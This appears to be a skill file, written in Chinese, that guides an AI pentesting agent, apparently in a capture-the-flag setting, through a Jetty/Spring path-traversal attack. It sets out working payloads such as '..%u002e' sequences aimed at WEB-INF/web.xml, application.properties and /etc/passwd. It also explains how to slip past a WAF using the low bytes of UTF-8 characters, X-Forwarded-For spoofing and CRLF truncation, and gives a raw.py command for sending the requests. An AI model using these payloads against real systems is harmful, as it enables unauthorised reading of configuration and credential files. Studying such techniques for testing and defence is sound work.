---
name: jetty-utf8-traversal
when: 目标像是 Java/Spring 网关，想读 WEB-INF、配置文件或别的系统目录，且普通 ../ 被 400/403 挡掉
triggers: jetty, spring, %u002e, 路径穿越, traversal, WEB-INF, 网关, gateway
---

# Jetty `%u002e` 路径穿越（UTF-8 低字节编码）

## 适用
- 响应头/报错里有 `Jetty`、`Spring`、`Whitelabel Error Page`，或 `/doc/`、`/files/` 这类静态转发入口。
- 普通的 `../`、`%2e%2e%2f`、`..%2f` 被 WAF 或 Spring 的 `UrlPathHelper` 归一化掉（返回 400/403/404）。

## 步骤
1. **确认归一化层存在**：请求 `/a/../b`、`/a/%2e%2e/b`、`/a/..%2f/b`，记录三者状态码差异。
   Spring MVC 在进入 `DispatcherServlet` 前会把 `%2e` 解码再 normalize，所以这些都会变成 `/b`；
   如果 `/b` 存在而 `/a/../b` 返回 404，说明路径在进入 Servlet 前被规范化（这就是可利用的信号）。
2. **找可写的目标路径**：优先 `/WEB-INF/web.xml`、`/WEB-INF/classes/application.properties`、
   `/etc/passwd`、以及题目提示里提到的「三个系统」。先读短文件，读长的用 `Range: bytes=0-2048`。
3. **构造 `%u002e`**：`..` → `..%u002e`（Spring 看到 `..%u002e` 不是 `..`，不归一化；
   Jetty 解码时把 `%u002e` 解成 `.`，于是变成 `...` 或 `../`）。
   实战常用形态：`/static/..%u002e/..%u002e/WEB-INF/web.xml`。
4. **用汉字低字节绕 WAF**：如果 `%u002e` 被拦，用 UTF-8 字符代替，其低字节正是想要的 ASCII：
   - `阮` U+962E → UTF-8 `E9 98 AE`，低字节 `0x2E` = `.`
   - `严` U+4E25 → `E4 B8 A5`，低字节 `0x25` = `%`
   - `灵` U+7075 → `E7 81 B5`，低字节 `0x75` = `u`
   拼出 `.%u002e` 的等价字节流：`阮严灵00 2e`，具体拼法取决于过滤粒度，逐字节试。
5. **必须发原始字节**：Python 的 `http.client`/`urllib` 会把非 ASCII 字符百分号编码，把 `阮` 变成
   `%E9%98%AE`，到 Jetty 手里语意就变了。用 `tools/raw.py`：
   ```
   python3 /workspace/agent/tools/raw.py --host <ip> --port 8080 \
       --path '/doc/..%u002e/..%u002e/WEB-INF/web.xml'
   ```
   要发汉字变体时直接写在 `--path` 里，`raw.py` 按 UTF-8 原始字节发出。
6. **读到的第一个文件就是证据**：把请求行 + 响应头 + 关键正文存进报告（`report.py add T2 --kind evidence --evidence-file`）。

## 判据
- 成功：响应体里出现 `WEB-INF`、`<Context>`、`spring`、`datasource`、或业务记录字符串，且**不是**默认错误页。
- 失败：三种编码都返回同一个 404 页面（说明不是 Jetty，或路径前缀不对）→ 换目录（`/static/`、`/assets/`、`/download/`）。
- 半成功：返回 200 但 body 是 SPA 的 index.html → 这是 forwarded 的默认页，说明路径没生效，继续加 `..%u002e`。

## 失败分支
- 全 400/403：WAF 在 Jetty 之前拦，试 `--header 'X-Forwarded-For: 127.0.0.1'`、
  双斜杠 `//`、`;` 路径参数、`%0d%0a` 截断。
- 500 且栈里有 `IllegalArgumentException: Invalid character` → 编码没被接受，换成 `%u002e` 原样（不加汉字）。
- 读到了文件但都是静态资源：说明根目录算错，从 `/doc/` 逐层退到 `/`，每层试一次。
